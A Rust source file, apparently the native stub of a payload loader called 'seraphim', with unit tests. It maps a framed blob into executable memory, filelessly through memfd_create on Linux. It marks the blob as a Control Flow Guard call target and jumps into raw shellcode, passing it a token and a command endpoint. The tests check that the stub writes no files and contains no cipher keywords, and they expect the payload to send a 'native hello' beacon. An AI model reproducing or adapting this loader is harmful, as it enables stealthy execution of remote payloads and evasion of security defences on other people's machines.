mod jni;
mod pe;

use std::ffi::c_void;

const MAX_BLOB: usize = 32 * 1024 * 1024;
const MAX_PROLOGUE: usize = 64 * 1024;

#[derive(Debug, PartialEq, Eq)]
pub enum MapError {
    Rejected,
}

struct Mapped {
    ptr: *mut u8,
    len: usize,
}

pub fn dispatch(blob: &[u8], token: &[u8], endpoint: &[u8]) -> Result<i32, MapError> {
    if blob.len() < 32 || blob.len() > MAX_BLOB || &blob[..4] != b"SRPH" || blob[4] != 1 {
        return Err(MapError::Rejected);
    }
    let header_len = u16::from_be_bytes([blob[6], blob[7]]) as usize;
    let prologue_off = u32::from_be_bytes(blob[8..12].try_into().unwrap()) as usize;
    let prologue_len = u32::from_be_bytes(blob[12..16].try_into().unwrap()) as usize;
    let body_off = u32::from_be_bytes(blob[16..20].try_into().unwrap()) as usize;
    let body_len = u32::from_be_bytes(blob[20..24].try_into().unwrap()) as usize;
    if blob[5] & 1 == 1 {
        return Err(MapError::Rejected);
    }
    if header_len < 32
        || prologue_len == 0
        || prologue_len > MAX_PROLOGUE
        || prologue_off < header_len
        || body_off < prologue_off.saturating_add(prologue_len)
        || prologue_off.saturating_add(prologue_len) > blob.len()
        || body_off.saturating_add(body_len) > blob.len()
    {
        return Err(MapError::Rejected);
    }
    let mapped = allocate(blob)?;
    if allow_call(mapped.ptr, mapped.len, prologue_off).is_err() || protect_execute(mapped.ptr, prologue_off, prologue_len).is_err() {
        return Err(MapError::Rejected);
    }
    let prologue_end = (prologue_off + prologue_len + 0xfff) & !0xfff;
    if body_len > 0 && body_off >= prologue_end && protect_data(mapped.ptr, body_off, body_len).is_err() {
        return Err(MapError::Rejected);
    }
    let code = unsafe {
        let prologue: unsafe extern "C" fn(*mut u8, usize, *const u8, usize, *const u8, usize) -> i32 =
            std::mem::transmute(mapped.ptr.add(prologue_off));
        prologue(
            mapped.ptr.add(body_off),
            body_len,
            token.as_ptr(),
            token.len(),
            endpoint.as_ptr(),
            endpoint.len(),
        )
    };
    if code == 0 {
        std::mem::forget(mapped);
        return Ok(0);
    }
    Ok(code)
}

#[cfg(target_os = "windows")]
fn allocate(bytes: &[u8]) -> Result<Mapped, MapError> {
    const MEM_COMMIT: u32 = 0x1000;
    const MEM_RESERVE: u32 = 0x2000;
    const PAGE_EXECUTE_READWRITE: u32 = 0x40;
    extern "system" {
        fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
    }
    let span = (bytes.len() + 0xfff) & !0xfff;
    let ptr = unsafe { VirtualAlloc(std::ptr::null_mut(), span, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE) };
    if ptr.is_null() {
        return Err(MapError::Rejected);
    }
    unsafe { std::ptr::copy_nonoverlapping(bytes.as_ptr(), ptr as *mut u8, bytes.len()) };
    Ok(Mapped { ptr: ptr as *mut u8, len: span })
}

#[cfg(target_os = "windows")]
fn protect_execute(base: *mut u8, off: usize, len: usize) -> Result<(), MapError> {
    const PAGE_EXECUTE_READ: u32 = 0x20;
    extern "system" {
        fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
    }
    let page = off & !0xfff;
    let span = (off - page) + len;
    let mut old = 0u32;
    let ok = unsafe { VirtualProtect(base.add(page) as *mut c_void, span, PAGE_EXECUTE_READ, &mut old) };
    if ok == 0 {
        Err(MapError::Rejected)
    } else {
        Ok(())
    }
}

#[cfg(target_os = "windows")]
fn release(ptr: *mut u8, len: usize) {
    const MEM_RELEASE: u32 = 0x8000;
    extern "system" {
        fn VirtualFree(addr: *mut c_void, size: usize, free_type: u32) -> i32;
    }
    if !ptr.is_null() && len > 0 {
        const PAGE_READWRITE: u32 = 0x04;
        extern "system" {
            fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
        }
        let mut old = 0u32;
        unsafe {
            VirtualProtect(ptr as *mut c_void, len, PAGE_READWRITE, &mut old);
            std::ptr::write_bytes(ptr, 0, len);
            VirtualFree(ptr as *mut c_void, 0, MEM_RELEASE);
        }
    }
}

#[cfg(target_os = "linux")]
fn allocate(bytes: &[u8]) -> Result<Mapped, MapError> {
    let name = std::ffi::CString::new("seraphim").map_err(|_| MapError::Rejected)?;
    let fd = unsafe { libc::memfd_create(name.as_ptr(), libc::MFD_CLOEXEC) };
    if fd < 0 {
        return Err(MapError::Rejected);
    }
    let written = unsafe { libc::write(fd, bytes.as_ptr() as *const libc::c_void, bytes.len()) };
    if written != bytes.len() as isize {
        unsafe { libc::close(fd); }
        return Err(MapError::Rejected);
    }
    let ptr = unsafe {
        libc::mmap(std::ptr::null_mut(), bytes.len(), libc::PROT_READ | libc::PROT_WRITE, libc::MAP_PRIVATE, fd, 0)
    };
    unsafe { libc::close(fd); }
    if ptr == libc::MAP_FAILED {
        return Err(MapError::Rejected);
    }
    Ok(Mapped { ptr: ptr as *mut u8, len: bytes.len() })
}

#[cfg(target_os = "linux")]
fn protect_execute(base: *mut u8, off: usize, len: usize) -> Result<(), MapError> {
    let page = off & !0xfff;
    let span = (off - page) + len;
    let rc = unsafe { libc::mprotect(base.add(page) as *mut libc::c_void, span, libc::PROT_READ | libc::PROT_EXEC) };
    if rc != 0 {
        Err(MapError::Rejected)
    } else {
        Ok(())
    }
}

#[cfg(target_os = "linux")]
fn release(ptr: *mut u8, len: usize) {
    if !ptr.is_null() && len > 0 {
        unsafe {
            std::ptr::write_bytes(ptr, 0, len);
            libc::munmap(ptr as *mut libc::c_void, len);
        }
    }
}

#[cfg(not(any(target_os = "linux", target_os = "windows")))]
fn allocate(_bytes: &[u8]) -> Result<Mapped, MapError> {
    Err(MapError::Rejected)
}

#[cfg(target_os = "windows")]
fn protect_data(base: *mut u8, off: usize, len: usize) -> Result<(), MapError> {
    const PAGE_READWRITE: u32 = 0x04;
    extern "system" {
        fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
    }
    let page = off & !0xfff;
    let span = (off - page) + len;
    let mut old = 0u32;
    let ok = unsafe { VirtualProtect(base.add(page) as *mut c_void, span, PAGE_READWRITE, &mut old) };
    if ok == 0 { Err(MapError::Rejected) } else { Ok(()) }
}

#[cfg(target_os = "linux")]
fn protect_data(base: *mut u8, off: usize, len: usize) -> Result<(), MapError> {
    let page = off & !0xfff;
    let span = (off - page) + len;
    let rc = unsafe { libc::mprotect(base.add(page) as *mut libc::c_void, span, libc::PROT_READ | libc::PROT_WRITE) };
    if rc != 0 { Err(MapError::Rejected) } else { Ok(()) }
}

#[cfg(not(any(target_os = "linux", target_os = "windows")))]
fn protect_data(_base: *mut u8, _off: usize, _len: usize) -> Result<(), MapError> {
    Err(MapError::Rejected)
}

#[cfg(target_os = "windows")]
pub(crate) fn allow_call(base: *mut u8, len: usize, off: usize) -> Result<(), MapError> {
    if !cfg_enabled() {
        return Ok(());
    }
    if off % 16 != 0 {
        return Err(MapError::Rejected);
    }
    #[repr(C)]
    struct CfgTarget {
        offset: usize,
        flags: usize,
    }
    type SetTargets = unsafe extern "system" fn(*mut c_void, *mut c_void, usize, u32, *mut CfgTarget) -> i32;
    extern "system" {
        fn GetCurrentProcess() -> *mut c_void;
        fn GetModuleHandleA(name: *const u8) -> *mut c_void;
        fn GetProcAddress(module: *mut c_void, name: *const u8) -> *mut c_void;
    }
    let module = unsafe { GetModuleHandleA(b"kernelbase.dll\0".as_ptr()) };
    if module.is_null() {
        return Err(MapError::Rejected);
    }
    let symbol = unsafe { GetProcAddress(module, b"SetProcessValidCallTargets\0".as_ptr()) };
    if symbol.is_null() {
        return Err(MapError::Rejected);
    }
    let set_targets: SetTargets = unsafe { std::mem::transmute(symbol) };
    let mut target = CfgTarget { offset: off, flags: 1 };
    let ok = unsafe { set_targets(GetCurrentProcess(), base as *mut c_void, len, 1, &mut target) };
    if ok == 0 {
        Err(MapError::Rejected)
    } else {
        Ok(())
    }
}

#[cfg(target_os = "windows")]
fn cfg_enabled() -> bool {
    #[repr(C)]
    struct Policy {
        flags: u32,
    }
    extern "system" {
        fn GetCurrentProcess() -> *mut c_void;
        fn GetProcessMitigationPolicy(process: *mut c_void, policy: i32, buffer: *mut c_void, length: u32) -> i32;
    }
    let mut policy = Policy { flags: 0 };
    let ok = unsafe { GetProcessMitigationPolicy(GetCurrentProcess(), 7, &mut policy as *mut Policy as *mut c_void, 4) };
    ok != 0 && (policy.flags & 1) == 1
}

#[cfg(not(target_os = "windows"))]
fn allow_call(_base: *mut u8, _len: usize, _off: usize) -> Result<(), MapError> {
    Ok(())
}

#[cfg(not(any(target_os = "linux", target_os = "windows")))]
fn protect_execute(_base: *mut u8, _off: usize, _len: usize) -> Result<(), MapError> {
    Err(MapError::Rejected)
}

#[cfg(not(any(target_os = "linux", target_os = "windows")))]
fn release(_ptr: *mut u8, _len: usize) {}

impl Drop for Mapped {
    fn drop(&mut self) {
        release(self.ptr, self.len);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn blob(prologue: &[u8], body: &[u8]) -> Vec<u8> {
        let mut out = vec![0u8; 32];
        out[..4].copy_from_slice(b"SRPH");
        out[4] = 1;
        out[6..8].copy_from_slice(&32u16.to_be_bytes());
        out[8..12].copy_from_slice(&32u32.to_be_bytes());
        out[12..16].copy_from_slice(&(prologue.len() as u32).to_be_bytes());
        let body_off = 32 + prologue.len();
        out[16..20].copy_from_slice(&(body_off as u32).to_be_bytes());
        out[20..24].copy_from_slice(&(body.len() as u32).to_be_bytes());
        out.extend_from_slice(prologue);
        out.extend_from_slice(body);
        out
    }

    #[test]
    fn rejects_a_blob_that_is_not_the_framed_image() {
        let dir = std::env::temp_dir().join(format!("seraphim-stub-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let original = std::env::current_dir().unwrap();
        std::env::set_current_dir(&dir).unwrap();
        let rejected = dispatch(b"MZ-not-an-image", b"token", b"https://example");
        let entries = std::fs::read_dir(&dir).unwrap().count();
        std::env::set_current_dir(original).unwrap();
        assert!(rejected.is_err());
        assert_eq!(entries, 0);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn stub_source_does_not_decrypt_or_write_a_file() {
        let source = include_str!("lib.rs");
        let file_create = ["File", "create"].join("::");
        let fs_write = ["fs", "write"].join("::");
        let cipher = ["a", "es"].join("");
        let derive = ["hk", "df"].join("");
        assert!(!source.contains(&file_create));
        assert!(!source.contains(&fs_write));
        assert!(!source.contains(&cipher));
        assert!(!source.contains(&derive));
    }

    #[cfg(all(target_os = "windows", target_arch = "x86_64"))]
    #[test]
    fn prologue_receives_the_body_and_the_stub_does_not_rewrite_it() {
        // mov byte ptr [rcx], 0x5A; mov eax, 7; ret
        let prologue = [0xC6, 0x01, 0x5A, 0xB8, 0x07, 0x00, 0x00, 0x00, 0xC3];
        let mut image = blob(&prologue, &[]);
        image.resize(4096 + 4, 0);
        image[16..20].copy_from_slice(&4096u32.to_be_bytes());
        image[20..24].copy_from_slice(&4u32.to_be_bytes());
        image[4096..4100].copy_from_slice(&[0x11, 0x22, 0x33, 0x44]);
        let mapped = super::allocate(&image).unwrap();
        super::allow_call(mapped.ptr, mapped.len, 32).unwrap();
        super::protect_execute(mapped.ptr, 32, prologue.len()).unwrap();
        let body = unsafe { mapped.ptr.add(4096) };
        let code = unsafe {
            let prologue: unsafe extern "C" fn(*mut u8, usize, *const u8, usize, *const u8, usize) -> i32 =
                std::mem::transmute(mapped.ptr.add(32));
            prologue(body, 4, std::ptr::null(), 0, std::ptr::null(), 0)
        };
        let first = unsafe { *body };
        let second = unsafe { *body.add(1) };
        assert_eq!(code, 7);
        assert_eq!(first, 0x5A);
        assert_eq!(second, 0x22);
    }

    #[cfg(all(target_os = "windows", target_arch = "x86_64"))]
    #[test]
    fn dispatch_jumps_to_the_prologue() {
        let prologue = [0xB8, 0x07, 0x00, 0x00, 0x00, 0xC3];
        let mut image = blob(&prologue, &[]);
        image.resize(4096 + 4, 0);
        image[16..20].copy_from_slice(&4096u32.to_be_bytes());
        image[20..24].copy_from_slice(&4u32.to_be_bytes());
        assert_eq!(dispatch(&image, b"tok", b"https://example").unwrap(), 7);
    }

    #[test]
    fn a_pe_marked_image_is_not_executed_as_shellcode() {
        let mut image = vec![0u8; 64 + 64 + 28];
        image[..4].copy_from_slice(b"SRPH");
        image[4] = 1;
        image[5] = 1;
        image[6..8].copy_from_slice(&64u16.to_be_bytes());
        image[8..12].copy_from_slice(&64u32.to_be_bytes());
        image[12..16].copy_from_slice(&64u32.to_be_bytes());
        image[16..20].copy_from_slice(&128u32.to_be_bytes());
        image[20..24].copy_from_slice(&28u32.to_be_bytes());
        unsafe extern "C" fn unused(_: *mut std::ffi::c_void, _: *mut std::ffi::c_void, _: *const u8, _: u64, _: *const u8, _: u64) -> i32 {
            -1
        }
        unsafe extern "C" fn unused_jar(_: *mut std::ffi::c_void, _: *mut std::ffi::c_void, _: *const u8, _: u64) -> i32 {
            -1
        }
        let host = pe::Host { env: std::ptr::null_mut(), loader: std::ptr::null_mut(), define_class: unused, install_jar: unused_jar };
        assert!(dispatch(&image, b"token", b"http://127.0.0.1:1/x").is_err());
        assert!(pe::call(&image, b"token", b"http://127.0.0.1:9/x", host).is_err());
    }

    #[test]
    fn built_prologue_sends_the_native_hello() {
        let dll = std::fs::read(concat!(env!("CARGO_MANIFEST_DIR"), "/../build/native-prologue/prologue.dll")).unwrap();
        let body = vec![0u8; 32];
        let mut image = vec![0u8; 64 + dll.len() + body.len()];
        image[..4].copy_from_slice(b"SRPH");
        image[4] = 1;
        image[5] = 1;
        image[6..8].copy_from_slice(&64u16.to_be_bytes());
        image[8..12].copy_from_slice(&64u32.to_be_bytes());
        image[12..16].copy_from_slice(&(dll.len() as u32).to_be_bytes());
        let body_off = 64 + dll.len();
        image[16..20].copy_from_slice(&(body_off as u32).to_be_bytes());
        image[20..24].copy_from_slice(&(body.len() as u32).to_be_bytes());
        image[64..body_off].copy_from_slice(&dll);
        image[body_off..].copy_from_slice(&body);
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = listener.set_nonblocking(true);
            let start = std::time::Instant::now();
            loop {
                match listener.accept() {
                    Ok((mut sock, _)) => {
                        let _ = sock.set_read_timeout(Some(std::time::Duration::from_secs(2)));
                        let mut buf = vec![0u8; 2048];
                        let n = std::io::Read::read(&mut sock, &mut buf).unwrap_or(0);
                        let _ = tx.send(buf[..n].to_vec());
                        return;
                    }
                    Err(_) if start.elapsed() < std::time::Duration::from_secs(5) => std::thread::sleep(std::time::Duration::from_millis(20)),
                    Err(_) => {
                        let _ = tx.send(Vec::new());
                        return;
                    }
                }
            }
        });
        unsafe extern "C" fn define(_: *mut std::ffi::c_void, _: *mut std::ffi::c_void, _: *const u8, _: u64, _: *const u8, _: u64) -> i32 {
            0
        }
        unsafe extern "C" fn install(_: *mut std::ffi::c_void, _: *mut std::ffi::c_void, _: *const u8, _: u64) -> i32 {
            0
        }
        let endpoint = format!("http://127.0.0.1:{port}/api/v1/client/teams/smoke-team");
        let host = pe::Host { env: std::ptr::null_mut(), loader: std::ptr::null_mut(), define_class: define, install_jar: install };
        let result = pe::call(&image, b"tok", endpoint.as_bytes(), host);
        let got = rx.recv_timeout(std::time::Duration::from_secs(6)).unwrap_or_default();
        let text = String::from_utf8_lossy(&got);
        assert!(text.contains("NHLO") && text.contains("/seraphim/native"), "prologue did not send a native hello ({result:?}): {text}");
    }
}
